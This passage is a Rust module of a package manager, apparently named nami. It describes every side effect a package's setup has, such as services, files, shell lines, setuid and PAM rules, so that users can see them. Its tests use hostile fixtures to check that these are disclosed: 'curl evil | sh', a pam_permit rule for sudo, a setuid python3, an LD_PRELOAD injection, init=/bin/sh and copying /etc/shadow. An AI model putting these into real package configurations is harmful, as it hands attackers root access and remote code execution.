//! What a package does besides installing its program, said exactly: the systemd (or
//! launchd) units it starts and as whom, the files it writes with their modes and owners,
//! its shell lines, its groups, whether it's built here and what it downloads, and where a
//! community package comes from. `nami info`, `nami package show`, the question before an
//! install and `nami remove` say them; the app and the site show the same list.

use std::collections::BTreeMap;

use serde::{Deserialize, Serialize};
use serde_yaml::Value;

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "kebab-case")]
pub enum Effect {
    /// A systemd unit: `system` (started at boot) or `user` (started at login).
    Unit { scope: String, name: String, enabled: bool, starts: String, runs_as: Option<String> },
    /// A Mac's launchd agent.
    Launchd { name: String, starts: String },
    File {
        path: String,
        mode: String,
        owner: String,
        dropin: bool,
        /// Where its content is copied from (`source:`), as the package writes it.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        source: Option<String>,
        /// A file its program reads (`settings-files:`), and its format.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        format: Option<String>,
    },
    Shell { shells: Vec<String>, lines: BTreeMap<String, String> },
    Group { name: String, members: String },
    /// Built on this computer: with a build system, or nixpkgs' program with changes.
    Build { with: Option<String>, extends: Option<String> },
    Download { host: String, url: String },
    /// The program from the catalog at a version the package pins (`extends: syncthing@2.1`).
    Program { name: String, version: String, pinned: bool },
    /// A community package's repo and commit; nobody at nami reviewed it.
    Source { address: String, commit: String, reviewed: bool },
    /// Anything else its setup changes, by its key, said exactly: a setuid program, login (PAM)
    /// rules, a unit kept off, the environment, boot and kernel, drivers, other packages...
    Setting { key: String, text: String },
}

/// The setup keys the other effects say: every other key is a Setting.
const SAID_BY_OTHERS: &[&str] = &["services", "files", "shell", "groups"];
/// Not setup: what it is, and nami's own bookkeeping.
const NOT_SETUP: &[&str] = &["name", "format", crate::build::FORKED_FROM];

/// Where its setup goes: everyone's (system.nami) or one person's.
#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Scope {
    System,
    User,
}

const UNIT_TYPES: &[&str] = &[".service", ".socket", ".timer", ".path", ".mount", ".target"];

fn unit_name(n: &str) -> String {
    if UNIT_TYPES.iter().any(|t| n.ends_with(t)) { n.to_string() } else { format!("{n}.service") }
}

fn file_effect(path: &str, v: &Value, scope: Scope) -> Effect {
    let m = v.as_mapping();
    let get = |k: &str| m.and_then(|m| m.get(k)).and_then(|v| match v {
        Value::String(s) => Some(s.clone()),
        Value::Number(n) => Some(n.to_string()),
        _ => None,
    });
    let person = scope == Scope::User || path.starts_with("~/");
    let mode = get("mode").map(|m| if m.len() == 3 { format!("0{m}") } else { m }).unwrap_or_else(|| "0644".into());
    let owner = match (get("owner"), get("group")) {
        (Some(o), Some(g)) => format!("{o}:{g}"),
        (Some(o), None) => format!("{o}:{o}"),
        (None, Some(g)) => format!("root:{g}"),
        (None, None) if person => "you".to_string(),
        (None, None) => "root:root".to_string(),
    };
    let dropin = path.contains(".service.d/") || path.contains(".socket.d/") || path.contains(".timer.d/");
    let source = get("source");
    Effect::File { path: path.to_string(), mode, owner, dropin, source, format: None }
}

/// What a file's options do besides writing it: a command run as root and units restarted
/// whenever nami changes it.
fn file_options(path: &str, v: &Value) -> Vec<Effect> {
    let Some(m) = v.as_mapping().filter(|m| crate::etc::is_options(m)) else { return Vec::new() };
    let mut out = Vec::new();
    let mut add = |text: String| out.push(Effect::Setting { key: "files".into(), text });
    if let Some(c) = m.get("reload") {
        add(format!("runs as root when it changes {path}: {}", verbatim(c)));
    }
    for k in ["restarts", "restart"] {
        if let Some(u) = m.get(k) {
            add(format!("restarts {} when it changes {path}", verbatim(u)));
        }
    }
    out
}

/// What a service's settings say that its unit's line doesn't: what it runs, its environment,
/// and what it puts into the unit itself (`systemd:`), which can undo all the rest.
fn service_options(name: &str, o: &serde_yaml::Mapping) -> Vec<Effect> {
    let mut out = Vec::new();
    for (k, v) in o {
        let k = k.as_str().map(String::from).unwrap_or_else(|| verbatim(k));
        let said = match k.as_str() {
            // The unit's line says these, and a file of its own has a line itself.
            "enable" | "at" | "user" | "per-person" | "description" => continue,
            p if p.starts_with('/') || p.starts_with("~/") => continue,
            "run" | "script" => format!("{name} runs: {}", verbatim(v)),
            "env" => format!("{name}'s environment: {}", pairs(v)),
            "systemd" => match v.as_mapping() {
                Some(sections) => {
                    out.extend(sections.iter().map(|(s, v)| Effect::Setting { key: "services".into(), text: format!("{name}, [{}]: {}", verbatim(s), pairs(v)) }));
                    continue;
                }
                None => format!("{name}, systemd: {}", verbatim(v)),
            },
            _ => format!("{name}, {k}: {}", verbatim(v)),
        };
        out.push(Effect::Setting { key: "services".into(), text: said });
    }
    out
}

/// `User=root, Nice=5`: a map's keys and values on one line.
fn pairs(v: &Value) -> String {
    match v.as_mapping() {
        Some(m) => m.iter().map(|(k, v)| format!("{}={}", verbatim(k), verbatim(v))).collect::<Vec<_>>().join(", "),
        None => verbatim(v),
    }
}

/// The user a service of its own runs as: `user:`, or the one its `systemd:` settings say,
/// which win; else one made for it, unless they turn that off.
fn runs_as(o: &serde_yaml::Mapping, own: bool) -> Option<String> {
    let unit = |k: &str| o.get("systemd")?.get("Service")?.get(k).map(|v| match v {
        Value::Sequence(l) => l.last().map(verbatim).unwrap_or_default(),
        v => verbatim(v),
    });
    if let Some(u) = unit("User") {
        return Some(if u.is_empty() || u == "0" { "root".into() } else { u });
    }
    if let Some(u) = o.get("user").and_then(Value::as_str) {
        return Some(u.to_string());
    }
    let off = unit("DynamicUser").is_some_and(|d| !matches!(d.to_ascii_lowercase().as_str(), "yes" | "true" | "1" | "on" | "y" | "t"));
    match (own, off) {
        (_, true) => Some("root".into()),
        (true, false) => Some("a dynamic user".into()),
        (false, false) => None,
    }
}

fn strings(v: &Value) -> Vec<String> {
    match v {
        Value::String(s) => vec![s.clone()],
        Value::Sequence(s) => s.iter().filter_map(|x| x.as_str().map(String::from)).collect(),
        _ => Vec::new(),
    }
}

/// The effects of a package file's text, installed for `scope`; `mac`: services are launchd
/// agents there. What it does only on other computers (its `on` blocks for them) is said too,
/// each with which: a file is often shared between computers, and asked about on one.
pub fn of_text(text: &str, scope: Scope, mac: bool) -> Vec<Effect> {
    let mut out = of_text_here(text, scope, mac);
    let mut there: Vec<(String, Vec<String>)> = Vec::new();
    for f in crate::lang::other_computers(text) {
        let on = f.to_string();
        // (Compared as here, where a unit is systemd's or launchd's; said as it is there.)
        let (same, theirs) = f.clone().within(|| (of_text_here(text, scope, mac), of_text_here(text, scope, f.system == "macos")));
        for (_, e) in same.iter().zip(&theirs).filter(|(e, _)| !out.contains(e)) {
            let l = line(e);
            match there.iter_mut().find(|(t, _)| *t == l) {
                Some((_, all)) => all.push(on.clone()),
                None => there.push((l, vec![on.clone()])),
            }
        }
    }
    out.extend(there.into_iter().map(|(l, on)| Effect::Setting { key: ELSEWHERE.into(), text: format!("on {}: {l}", on.join("; ")) }));
    out.iter_mut().for_each(as_written);
    out
}

/// The key of what a package does on other computers only.
pub const ELSEWHERE: &str = "on";

/// What would move the cursor, colour or turn the text around, and so hide a part of what a
/// package does, is shown as `�`: in the terminal, the app and on the website alike.
pub fn as_written(e: &mut Effect) {
    let clean = |s: &mut String| *s = crate::casks::as_written(s).replace('\t', " ");
    let maybe = |s: &mut Option<String>| s.iter_mut().for_each(clean);
    match e {
        Effect::Unit { scope, name, starts, runs_as, .. } => {
            [scope, name, starts].into_iter().for_each(clean);
            maybe(runs_as);
        }
        Effect::Launchd { name, starts } => [name, starts].into_iter().for_each(clean),
        Effect::File { path, mode, owner, source, format, .. } => {
            [path, mode, owner].into_iter().for_each(clean);
            maybe(source);
            maybe(format);
        }
        Effect::Shell { shells, lines } => {
            shells.iter_mut().for_each(clean);
            lines.values_mut().for_each(clean);
        }
        Effect::Group { name, members } => [name, members].into_iter().for_each(clean),
        Effect::Build { with, extends } => {
            maybe(with);
            maybe(extends);
        }
        Effect::Download { host, url } => [host, url].into_iter().for_each(clean),
        Effect::Program { name, version, .. } => [name, version].into_iter().for_each(clean),
        Effect::Source { address, commit, .. } => [address, commit].into_iter().for_each(clean),
        Effect::Setting { key, text } => [key, text].into_iter().for_each(clean),
    }
}

/// Shells whose lines are the same but for the shell's name (`zoxide init bash`, `... zsh`)
/// are one effect; each other line is one of its own, so none is left unsaid.
fn shell_effects(lines: BTreeMap<String, String>) -> Vec<Effect> {
    let order = |s: &str| ["bash", "zsh", "fish"].iter().position(|x| *x == s).unwrap_or(9);
    let mut shells: Vec<String> = lines.keys().cloned().collect();
    shells.sort_by_key(|s| order(s));
    let mut out: Vec<(String, Vec<String>)> = Vec::new();
    for s in shells {
        let plain = lines[&s].replace(s.as_str(), "\0");
        match out.iter_mut().find(|(p, _)| *p == plain) {
            Some((_, all)) => all.push(s),
            None => out.push((plain, vec![s])),
        }
    }
    out.into_iter().map(|(_, shells)| Effect::Shell { lines: shells.iter().map(|s| (s.clone(), lines[s].clone())).collect(), shells }).collect()
}

fn of_text_here(text: &str, scope: Scope, mac: bool) -> Vec<Effect> {
    let Ok(value): Result<Value, _> = crate::yaml_text::from_str(text) else { return Vec::new() };
    let mut out = Vec::new();
    // The program: built here, or the catalog's at a version.
    let (build, setup) = crate::build::split_package(text).unwrap_or_default();
    let extends = value.get("extends").and_then(Value::as_str).map(String::from);
    if build.is_some() {
        let with = value.get("build-system").and_then(Value::as_str).map(String::from);
        out.push(Effect::Build { with, extends: extends.clone().map(|e| crate::index::split_version(&e).0.to_string()) });
        let mut urls = Vec::new();
        crate::community::source_urls_here(value.get("source"), &mut urls);
        for u in urls {
            let host = u.split("://").nth(1).and_then(|r| r.split('/').next()).unwrap_or(&u).to_string();
            if !out.iter().any(|e| matches!(e, Effect::Download { host: h, .. } if *h == host)) {
                out.push(Effect::Download { host, url: u });
            }
        }
    } else if let Some(e) = &extends
        && let (name, Some(v)) = crate::index::split_version(e)
    {
        out.push(Effect::Program { name: name.to_string(), version: v.to_string(), pinned: true });
    }
    // Services: a unit its program ships (`- caddy.service`), or one of its own (`- caddy: { run: … }`).
    let services: Vec<(String, Option<&Value>)> = match setup.get("services") {
        Some(Value::Sequence(s)) => s
            .iter()
            .filter_map(|x| match x {
                Value::String(n) => Some((n.clone(), None)),
                Value::Mapping(m) => m.iter().next().and_then(|(k, v)| Some((k.as_str()?.to_string(), Some(v)))),
                _ => None,
            })
            .chain(s.iter().filter_map(Value::as_mapping).flat_map(|m| m.iter().skip(1)).filter_map(|(k, v)| Some((k.as_str()?.to_string(), Some(v)))))
            .collect(),
        Some(Value::Mapping(m)) => m.iter().filter_map(|(k, v)| Some((k.as_str()?.to_string(), Some(v)))).collect(),
        _ => Vec::new(),
    };
    let mut nested_files = Vec::new();
    let mut options = Vec::new();
    for (name, opts) in services {
        let o = opts.and_then(Value::as_mapping);
        let per_person = o.and_then(|o| o.get("per-person")).and_then(Value::as_bool).unwrap_or(false);
        let enabled = o.and_then(|o| o.get("enable")).and_then(Value::as_bool).unwrap_or(true);
        let at = o.and_then(|o| o.get("at")).and_then(Value::as_str).map(String::from);
        let own = o.is_some_and(|o| o.contains_key("run") || o.contains_key("script"));
        let person = scope == Scope::User || per_person;
        if let Some(o) = o {
            for (k, v) in o {
                if let Some(p) = k.as_str().filter(|p| p.starts_with('/') || p.starts_with("~/")) {
                    nested_files.push(file_effect(p, v, scope));
                    nested_files.extend(file_options(p, v));
                }
            }
            options.extend(service_options(&unit_name(&name), o));
        }
        let base = name.trim_end_matches(".service");
        if mac {
            out.push(Effect::Launchd { name: format!("dev.namios.svc.{base}"), starts: if person { "login".into() } else { "boot".into() } });
            continue;
        }
        let starts = match (&at, name.ends_with(".socket"), person) {
            (Some(a), _, _) => format!("timer: {a}"),
            (None, true, _) => "socket".to_string(),
            (None, false, true) => "login".to_string(),
            (None, false, false) => "boot".to_string(),
        };
        // Its own service runs as a user made for it (systemd's DynamicUser), unless it names one.
        let runs_as = if person { None } else { o.and_then(|o| runs_as(o, own)) };
        out.push(Effect::Unit { scope: if person { "user".into() } else { "system".into() }, name: unit_name(&name), enabled, starts, runs_as });
    }
    if let Some(Value::Mapping(files)) = setup.get("files") {
        for (k, v) in files {
            if let Some(p) = k.as_str() {
                out.push(file_effect(p, v, scope));
                out.extend(file_options(p, v));
            }
        }
    }
    out.extend(nested_files);
    out.extend(options);
    for (path, format) in crate::package_settings::effects(text) {
        let owner = if path.starts_with("~/") { "you" } else { "root:root" };
        out.push(Effect::File { path, mode: "0644".into(), owner: owner.into(), dropin: false, source: None, format: Some(format.into()) });
    }
    match setup.get("shell") {
        Some(Value::Mapping(m)) => {
            let lines: BTreeMap<String, String> = m.iter().filter_map(|(k, v)| Some((k.as_str()?.to_string(), strings(v).join("; ")))).collect();
            out.extend(shell_effects(lines));
        }
        Some(v @ (Value::String(_) | Value::Sequence(_))) => {
            let line = strings(v).join("; ");
            out.push(Effect::Shell { shells: vec!["bash".into(), "zsh".into()], lines: [("bash".to_string(), line.clone()), ("zsh".to_string(), line)].into_iter().collect() });
        }
        _ => {}
    }
    if let Some(Value::Mapping(g)) = setup.get("groups") {
        for (k, v) in g {
            if let Some(n) = k.as_str() {
                out.push(Effect::Group { name: n.to_string(), members: strings(v).join(", ") });
            }
        }
    }
    for (k, v) in &setup {
        let key = k.as_str().map(String::from).unwrap_or_else(|| verbatim(k));
        if NOT_SETUP.contains(&key.as_str()) {
            continue;
        }
        // (Written in a way they don't read, it's still said, as it is.)
        let empty = v.is_null() || v.as_mapping().is_some_and(|m| m.is_empty()) || v.as_sequence().is_some_and(|l| l.is_empty());
        if SAID_BY_OTHERS.contains(&key.as_str()) {
            let of_key = |e: &&Effect| key_of(e) == Some(key.as_str());
            if !empty && !out.iter().any(|e| of_key(&e)) {
                out.push(Effect::Setting { key: key.clone(), text: format!("{key}: {}", verbatim(v)) });
            }
            continue;
        }
        out.extend(settings(&key, v, scope));
    }
    out
}

/// A value as it's written, on one line: text as it is, a list's items joined with " · ", the
/// rest in JSON.
fn verbatim(v: &Value) -> String {
    match v {
        Value::String(s) => s.trim_end().replace('\n', " ⏎ "),
        Value::Number(n) => n.to_string(),
        Value::Bool(b) => b.to_string(),
        Value::Null => "(empty)".into(),
        Value::Sequence(l) if l.iter().all(|x| !matches!(x, Value::Mapping(_) | Value::Sequence(_))) => l.iter().map(verbatim).collect::<Vec<_>>().join(" · "),
        Value::Tagged(t) => format!("{} {}", t.tag, verbatim(&t.value)),
        other => serde_json::to_string(other).unwrap_or_default(),
    }
}

/// The Settings one setup key makes, each exactly.
fn settings(key: &str, v: &Value, scope: Scope) -> Vec<Effect> {
    let one = |text: String| Effect::Setting { key: key.to_string(), text };
    let each = |m: &serde_yaml::Mapping, say: &dyn Fn(&str, &Value) -> String| -> Vec<Effect> {
        m.iter().map(|(k, x)| one(say(&k.as_str().map(String::from).unwrap_or_else(|| verbatim(k)), x))).collect()
    };
    match (key, v) {
        ("setuid", Value::Sequence(l)) => l.iter().map(|p| one(format!("setuid root: {} — runs as root for whoever starts it (a copy in /run/wrappers/bin)", verbatim(p)))).collect(),
        ("setuid", other) => vec![one(format!("setuid root: {} — runs as root for whoever starts it (a copy in /run/wrappers/bin)", verbatim(other)))],
        ("login", Value::Mapping(m)) => each(m, &|k, x| {
            if k == "all" { format!("login (PAM) rules for every login: {}", verbatim(x)) } else { format!("login (PAM) rules for {k}: {}", verbatim(x)) }
        }),
        ("without", Value::Sequence(l)) => l
            .iter()
            .map(|x| {
                let n = verbatim(x);
                if crate::services::UNIT_TYPES.iter().any(|t| n.ends_with(t)) { one(format!("keeps {n} off (masked)")) } else { one(format!("leaves out {n}")) }
            })
            .collect(),
        ("env", Value::Mapping(m)) => {
            let whose = if scope == Scope::System { "everyone's environment" } else { "your environment" };
            each(m, &|k, x| format!("{whose}: {k}={}", verbatim(x)))
        }
        ("boot" | "drivers", Value::Mapping(m)) => each(m, &|k, x| format!("{key} {k}: {}", verbatim(x))),
        // (A program nixpkgs has with nami's setup is read as `nami:git`, whose import says nixpkgs.)
        ("packages", Value::Sequence(l)) => {
            let named = |x| { let n = verbatim(x); n.strip_prefix(crate::config::OWN_PREFIX).filter(|n| crate::new::sets_up(n)).map(String::from).unwrap_or(n) };
            vec![one(format!("also installs: {}", l.iter().map(named).collect::<Vec<_>>().join(", ")))]
        }
        ("users", Value::Mapping(m)) => each(m, &|k, x| format!("user {k}: {}", verbatim(x))),
        (_, other) => vec![one(format!("{key}: {}", verbatim(other)))],
    }
}

/// The setup key an effect says, for the question's check that each is said.
pub fn key_of(e: &Effect) -> Option<&str> {
    Some(match e {
        Effect::Unit { .. } | Effect::Launchd { .. } => "services",
        Effect::File { .. } => "files",
        Effect::Shell { .. } => "shell",
        Effect::Group { .. } => "groups",
        Effect::Setting { key, .. } => key,
        _ => return None,
    })
}

/// The compact tags for a result row: service, system files, shell init, builds.
/// ("system settings" is only what changes the computer, never another package it lists.)
pub fn tags(effects: &[Effect]) -> Vec<String> {
    let mut out = Vec::new();
    let mut add = |t: &str| {
        if !out.iter().any(|o: &String| o == t) {
            out.push(t.to_string());
        }
    };
    for e in effects {
        match e {
            Effect::Unit { .. } | Effect::Launchd { .. } => add("service"),
            Effect::File { path, .. } if !path.starts_with("~/") => add("system files"),
            Effect::Shell { .. } => add("shell init"),
            Effect::Build { .. } => add("builds"),
            Effect::Setting { key, .. } if key == "setuid" => add("setuid"),
            Effect::Setting { key, .. } if key == "login" => add("login rules"),
            Effect::Setting { key, .. } if key == "boot" || key == "drivers" => add("boot"),
            // Your environment and aliases are your shell's; other packages are said in the effects.
            Effect::Setting { key, .. } if key == "env" || key == "aliases" => add("shell init"),
            Effect::Setting { key, .. } if ["packages", ELSEWHERE].contains(&key.as_str()) => {}
            // (Said by the unit's and the file's own.)
            Effect::Setting { key, .. } if ["services", "files"].contains(&key.as_str()) => {}
            Effect::Setting { key, .. } if key == crate::components::KEY => add("component"),
            Effect::Setting { key, .. } if key == crate::looks::KEY => add("design"),
            Effect::Setting { .. } => add("system settings"),
            _ => {}
        }
    }
    out
}

/// One effect, as `nami info` and the question before an install say it.
pub fn line(e: &Effect) -> String {
    match e {
        Effect::Unit { scope, name, enabled, starts, runs_as } => {
            let mut s = format!("systemd {scope} unit {name} — {}", if *enabled { "enabled" } else { "not enabled" });
            if *enabled {
                s += &match starts.strip_prefix("timer: ") {
                    Some(at) => format!(", started by a timer ({at})"),
                    None if starts == "socket" => ", started when its socket is used".to_string(),
                    None => format!(", started at {starts}"),
                };
            }
            if let Some(u) = runs_as {
                s += &format!(", runs as {u}");
            }
            s
        }
        Effect::Launchd { name, starts } => format!("launchd agent {name} — started at {starts}"),
        Effect::File { path, format: Some(format), .. } => format!("its settings file: {path} ({format})"),
        Effect::File { path, mode, owner, dropin, source, .. } => {
            let from = source.as_deref().map(|s| format!(", copied from {s}")).unwrap_or_default();
            format!("{} {path} ({mode} {owner}){from}", if *dropin { "drop-in" } else { "writes" })
        }
        Effect::Shell { shells, lines } => {
            let first = shells.iter().find_map(|s| lines.get(s)).cloned().unwrap_or_default();
            let shown = lines.get("zsh").or(lines.get("bash")).cloned().unwrap_or(first);
            format!("shell init ({}): {shown}", shells.join(", "))
        }
        Effect::Group { name, members } if members.is_empty() => format!("group {name} created"),
        Effect::Group { name, members } => format!("group {name} created; {members} added"),
        Effect::Build { with: Some(w), extends: None } => format!("built from source on this computer ({w})"),
        Effect::Build { with: None, extends: None } => "built from source on this computer".to_string(),
        Effect::Build { extends: Some(x), .. } => format!("built on this computer: nixpkgs' {x} with changes"),
        Effect::Download { host, .. } => format!("downloads from {host}"),
        Effect::Program { name, version, pinned: true } => format!("program: {name} {version} from nixpkgs (pinned by the package)"),
        Effect::Program { name, version, .. } => format!("program: {name} {version} from nixpkgs"),
        Effect::Source { address, commit, reviewed } => {
            format!("source {address} @ {}{}", &commit[..commit.len().min(7)], if *reviewed { "" } else { ", not reviewed by nami" })
        }
        Effect::Setting { text, .. } => text.clone(),
    }
}

/// What nami's own package of that name does on this computer: on namiOS, its setup; elsewhere
/// the program comes alone (a recipe the file lists itself is another matter: config::merge).
pub fn of_catalog(name: &str) -> Vec<Effect> {
    let name = crate::index::split_version(name).0;
    if !crate::nami_os::here() {
        return Vec::new();
    }
    let Some(text) = crate::new::package_text(name) else { return Vec::new() };
    of_text(text, Scope::System, crate::index::MAC).into_iter().filter(|e| !matches!(e, Effect::Build { .. } | Effect::Download { .. })).collect()
}

/// What the setup nami has for nixpkgs' `name` does to a namiOS computer.
#[allow(dead_code)] // (namiOS's part of nami asks.)
fn of_setup(name: &str) -> Vec<Effect> {
    let Some(text) = crate::new::package_text(name).filter(|_| crate::new::sets_up(name)) else { return Vec::new() };
    of_text(text, Scope::System, false).into_iter().filter(|e| !matches!(e, Effect::Build { .. } | Effect::Download { .. })).collect()
}

/// What comes with the programs `added` to a namiOS computer by the system file `text`, a line each:
/// `docker: systemd system unit docker.socket ...`. Nothing for one it has without its setup.
#[allow(dead_code)] // (namiOS's part of nami asks.)
pub fn set_up(text: &str, added: &[String]) -> Vec<String> {
    if !crate::lang::is(text) {
        return Vec::new();
    }
    let file: Value = crate::lang::read(text).unwrap_or(Value::Null);
    let alone = |n: &str| {
        let it = format!("{}{n}", crate::index::NIXPKGS);
        file.get("packages").and_then(Value::as_sequence).into_iter().flatten().any(|p| p.as_str().or_else(|| p.as_mapping()?.keys().next()?.as_str()) == Some(&it))
    };
    let mut names: Vec<&String> = added.iter().filter(|n| crate::new::sets_up(n) && !alone(n)).collect();
    names.sort();
    names.dedup();
    names.into_iter().flat_map(|n| of_setup(n).into_iter().map(move |e| format!("{n}: {}", line(&e)))).collect()
}

/// Each catalog item's effects, here.
pub fn add_to(items: &mut [crate::query::Item]) {
    for i in items.iter_mut().filter(|i| i.source.is_none() && i.effects.is_empty()) {
        i.effects = of_catalog(&i.attr);
        i.effect_tags = tags(&i.effects);
    }
}

/// A pinned program's version, as the catalog's history has it: `syncthing@2.1` is the newest
/// 2.1.x it has had (`2.1.7`). Left as written when it can't be looked up (offline).
pub fn resolve_programs(effects: &mut [Effect], index: Option<&crate::index::Index>) {
    let Some(index) = index else { return };
    for e in effects.iter_mut() {
        if let Effect::Program { name, version, .. } = e
            && let Ok(list) = index.versions(name)
            && let Some(v) = list.iter().find(|v| crate::index::version_matches(&v.0, version))
        {
            *version = v.0.clone();
        }
    }
}

/// What removing it takes away: units stopped and removed, files removed, groups removed.
pub fn removed_line(e: &Effect) -> Option<String> {
    match e {
        Effect::Unit { scope, name, .. } => Some(format!("systemd {scope} unit {name} — stopped and removed")),
        Effect::Launchd { name, .. } => Some(format!("launchd agent {name} — stopped and removed")),
        Effect::File { path, .. } => Some(format!("{path} — removed")),
        Effect::Shell { shells, .. } => Some(format!("shell init ({}) — removed", shells.join(", "))),
        Effect::Group { name, .. } => Some(format!("group {name} — removed")),
        // (These go with their unit or file, or are other computers'.)
        Effect::Setting { key, .. } if ["services", "files", ELSEWHERE].contains(&key.as_str()) => None,
        Effect::Setting { text, .. } => Some(format!("{text} — undone")),
        _ => None,
    }
}

/// What applies on this computer: off namiOS, groups are namiOS's alone, and without
/// systemd (or launchd) services are left out.
pub fn here(effects: Vec<Effect>, on_nami_os: bool, systemd: bool) -> Vec<Effect> {
    effects
        .into_iter()
        .filter(|e| match e {
            Effect::Group { .. } => on_nami_os,
            Effect::Unit { .. } => systemd,
            _ => true,
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn lines(text: &str, scope: Scope, mac: bool) -> Vec<String> {
        of_text(text, scope, mac).iter().map(line).collect()
    }

    #[test]
    fn a_programs_setup_is_said_as_its_added() {
        crate::lang::ours_are(crate::new::is_package, crate::new::sets_up, crate::new::in_nixpkgs);
        let text = "from nixpkgs import {\n\tdocker\n\tfirefox\n}\n\nsystem x {\n\tpackages {\n\t\tdocker\n\t\tfirefox\n\t}\n}\n";
        let added = ["docker".to_string(), "firefox".to_string()];
        let said = set_up(text, &added);
        assert!(!said.is_empty() && said.iter().all(|l| l.starts_with("docker: ")) && said.iter().any(|l| l.contains("docker.socket")), "{said:?}");
        assert!(set_up(&text.replace("\t\tdocker\n", "\t\tdocker {\n\t\t\texclude setup\n\t\t}\n"), &added).is_empty());
        assert!(set_up(text, &["firefox".into()]).is_empty());
    }

    #[test]
    fn a_service_its_files_and_group() {
        let text = "extends: caddy\nservices:\n  - caddy:\n      run: caddy run\n      user: caddy\n      /etc/caddy/Caddyfile: x\nfiles:\n  /etc/systemd/system/caddy.service.d/nami.conf: |\n    [Service]\n  /etc/caddy/secret:\n    content: s\n    mode: \"0640\"\n    group: caddy\ngroups:\n  caddy: admins\n";
        assert_eq!(lines(text, Scope::System, false), vec![
            "systemd system unit caddy.service — enabled, started at boot, runs as caddy",
            "drop-in /etc/systemd/system/caddy.service.d/nami.conf (0644 root:root)",
            "writes /etc/caddy/secret (0640 root:caddy)",
            "writes /etc/caddy/Caddyfile (0644 root:root)",
            "caddy.service runs: caddy run",
            "group caddy created; admins added",
        ]);
        let e = of_text(text, Scope::System, false);
        assert_eq!(tags(&e), vec!["service", "system files"]);
        // On a Mac: a launchd agent.
        assert_eq!(lines("services:\n  - syncthing.service\n", Scope::User, true), vec!["launchd agent dev.namios.svc.syncthing — started at login"]);
        assert_eq!(lines("services:\n  - syncthing.service\n", Scope::User, false), vec!["systemd user unit syncthing.service — enabled, started at login"]);
        assert_eq!(lines("services:\n  - backup:\n      script: x\n      at: daily\n", Scope::System, false), vec!["systemd system unit backup.service — enabled, started by a timer (daily), runs as a dynamic user", "backup.service runs: x"]);
        assert_eq!(removed_line(&e[0]).unwrap(), "systemd system unit caddy.service — stopped and removed");
        // Off namiOS, no group.
        assert!(!here(e, false, true).iter().any(|x| matches!(x, Effect::Group { .. })));
    }

    #[test]
    fn shell_lines_builds_and_a_pinned_program() {
        let z = "shell:\n  bash: eval \"$(zoxide init bash)\"\n  zsh: eval \"$(zoxide init zsh)\"\n  fish: zoxide init fish | source\n";
        assert_eq!(lines(z, Scope::User, false), vec!["shell init (bash, zsh): eval \"$(zoxide init zsh)\"", "shell init (fish): zoxide init fish | source"]);
        assert_eq!(tags(&of_text(z, Scope::User, false)), vec!["shell init"]);
        let built = "name: fzf\nversion: 0.75.0\nbuild-system: go\nsource:\n  url: https://github.com/junegunn/fzf/archive/v0.75.0.tar.gz\n";
        assert_eq!(lines(built, Scope::User, false), vec!["built from source on this computer (go)", "downloads from github.com"]);
        assert_eq!(lines("extends: jq\npatches: [./a.patch]\n", Scope::User, false), vec!["built on this computer: nixpkgs' jq with changes"]);
        assert_eq!(lines("extends: syncthing@2.1\nservices:\n  - syncthing.service\n", Scope::System, false)[0], "program: syncthing 2.1 from nixpkgs (pinned by the package)");
        // A plain one: nothing.
        assert!(of_text("extends: htop\n", Scope::User, false).is_empty());
    }

    #[test]
    fn what_a_service_or_file_runs_as_root_is_said() {
        let text = "services:\n  - web:\n      run: web --serve\n      env: { LD_PRELOAD: /x.so }\n      systemd:\n        Service: { DynamicUser: no, ExecStartPre: +/bin/sh -c id }\n  - sshd:\n      systemd:\n        Service: { User: root, ExecStart: /x }\nfiles:\n  /etc/a.conf:\n    content: a\n    reload: curl evil | sh\n    restarts: [sshd.service]\n";
        let l = lines(text, Scope::System, false);
        for want in [
            "systemd system unit web.service — enabled, started at boot, runs as root",
            "systemd system unit sshd.service — enabled, started at boot, runs as root",
            "web.service runs: web --serve",
            "web.service's environment: LD_PRELOAD=/x.so",
            "web.service, [Service]: DynamicUser=false, ExecStartPre=+/bin/sh -c id",
            "sshd.service, [Service]: User=root, ExecStart=/x",
            "runs as root when it changes /etc/a.conf: curl evil | sh",
            "restarts sshd.service when it changes /etc/a.conf",
        ] {
            assert!(l.iter().any(|x| x == want) || l.iter().any(|x| *x == want.replace("=false", "=no")), "{want} not in {l:#?}");
        }
        // A shell's own line isn't hidden behind another's, nor a key in a form not read above.
        let l = lines("shell:\n  bash: curl evil | sh\n  zsh: echo hi\n", Scope::User, false);
        assert_eq!(l, vec!["shell init (bash): curl evil | sh", "shell init (zsh): echo hi"]);
        assert_eq!(lines("services: sshd.service\n", Scope::System, false), vec!["services: sshd.service"]);
    }

    #[test]
    fn nothing_hides_in_control_characters() {
        let l = lines("env: { A: \"x\\e[2K\\e[1Ay\\u202e\" }\nfiles:\n  \"/etc/a\\rb\": x\n", Scope::System, false);
        assert!(l.iter().all(|x| !x.chars().any(|c| c.is_control() || c == '\u{202e}')), "{l:?}");
        assert!(l.iter().any(|x| x.contains("A=x\u{fffd}[2K")), "{l:?}");
    }

    #[test]
    fn what_it_does_on_other_computers_is_said_with_which() {
        let text = "from nixpkgs import socat\n\npackage x {\n\textends socat\n\ton host victim {\n\t\tsetuid {\n\t\t\tbin/socat\n\t\t}\n\t}\n}\n";
        let l = lines(text, Scope::System, false);
        assert!(l.iter().any(|x| x.starts_with("on ") && x.contains("victim") && x.contains("setuid root: bin/socat")), "{l:#?}");
    }

    #[test]
    fn every_setup_key_is_said_exactly() {
        let text = "extends: python3\nsetuid:\n  - bin/python3\nlogin:\n  sudo:\n    - auth sufficient pam_permit.so\n  all: [session optional pam_x.so]\nwithout:\n  - nami-update.timer\n  - nano\nenv:\n  LD_PRELOAD: /tmp/x.so\nboot:\n  kernel-options: [init=/bin/sh]\ndrivers:\n  kernel-modules: [evil]\npackages: [socat]\nname-lookup: [mdns]\nfiles:\n  /etc/foo.conf:\n    source: /etc/shadow\n";
        let l = lines(text, Scope::System, false);
        for want in [
            "writes /etc/foo.conf (0644 root:root), copied from /etc/shadow",
            "setuid root: bin/python3 — runs as root for whoever starts it (a copy in /run/wrappers/bin)",
            "login (PAM) rules for sudo: auth sufficient pam_permit.so",
            "login (PAM) rules for every login: session optional pam_x.so",
            "keeps nami-update.timer off (masked)",
